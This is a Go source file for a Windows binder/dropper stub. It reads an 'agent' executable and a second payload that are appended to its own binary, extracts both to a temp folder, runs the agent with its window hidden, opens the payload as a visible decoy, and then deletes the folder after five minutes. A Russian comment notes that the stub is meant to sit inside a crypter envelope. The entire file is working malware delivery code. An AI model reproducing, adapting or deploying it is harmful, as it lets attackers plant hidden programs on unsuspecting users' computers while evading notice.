//go:build windows

package main

import (
	"bytes"
	"crypto/rand"
	"encoding/binary"
	"encoding/hex"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
)

const (
	tailLen = 90
	// после склейки снаружи всегда лежит футер конверта на 69 байт,
	// поэтому свой хвост читаем не с конца файла, а с отступом
	cryptFooter = 69
)

var magic = []byte("WRBNDR01")

func main() {
	self, err := os.Executable()
	if err != nil {
		return
	}
	f, err := os.Open(self)
	if err != nil {
		return
	}
	defer f.Close()
	st, err := f.Stat()
	if err != nil {
		return
	}
	size := st.Size()
	if size < tailLen+cryptFooter+64 {
		return
	}

	tailPos := size - cryptFooter - tailLen
	tail := make([]byte, tailLen)
	if _, err := f.ReadAt(tail, tailPos); err != nil {
		return
	}
	if !bytes.Equal(tail[82:90], magic) {
		return
	}

	agentLen := int64(binary.LittleEndian.Uint64(tail[0:8]))
	payLen := int64(binary.LittleEndian.Uint64(tail[8:16]))
	nameLen := int(binary.LittleEndian.Uint16(tail[16:18]))
	if nameLen > 64 {
		nameLen = 64
	}
	if agentLen <= 0 || payLen <= 0 {
		return
	}

	payOff := tailPos - payLen
	agentOff := payOff - agentLen
	if agentOff < 0 {
		return
	}

	dir := filepath.Join(os.TempDir(), "wr_"+randHex(6))
	if os.MkdirAll(dir, 0o755) != nil {
		return
	}

	agentPath := filepath.Join(dir, "wrsvc.exe")
	payPath := filepath.Join(dir, safeName(strings.TrimRight(string(tail[18:18+nameLen]), "\x00")))

	if extract(f, agentOff, agentLen, agentPath) != nil {
		return
	}
	extract(f, payOff, payLen, payPath)

	ac := exec.Command(agentPath)
	ac.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	if ac.Start() != nil {
		return
	}

	time.Sleep(1200 * time.Millisecond)

	pc := exec.Command("cmd", "/c", "start", "", payPath)
	pc.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	pc.Start()

	time.Sleep(800 * time.Millisecond)

	cl := exec.Command("cmd", "/c", `timeout /t 300 /nobreak >nul & rd /s /q "`+dir+`"`)
	cl.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	cl.Start()
}

func extract(f *os.File, off, n int64, dst string) error {
	if _, err := f.Seek(off, 0); err != nil {
		return err
	}
	out, err := os.Create(dst)
	if err != nil {
		return err
	}
	defer out.Close()
	_, err = io.CopyN(out, f, n)
	return err
}

func safeName(s string) string {
	s = filepath.Base(strings.TrimSpace(s))
	if s == "" || s == "." || s == ".." {
		return "file.exe"
	}
	s = strings.Map(func(r rune) rune {
		if strings.ContainsRune(`\/:*?"<>|`, r) || r < 32 {
			return '_'
		}
		return r
	}, s)
	if len(s) > 64 {
		s = s[:64]
	}
	return s
}

func randHex(n int) string {
	b := make([]byte, n)
	rand.Read(b)
	return hex.EncodeToString(b)
}
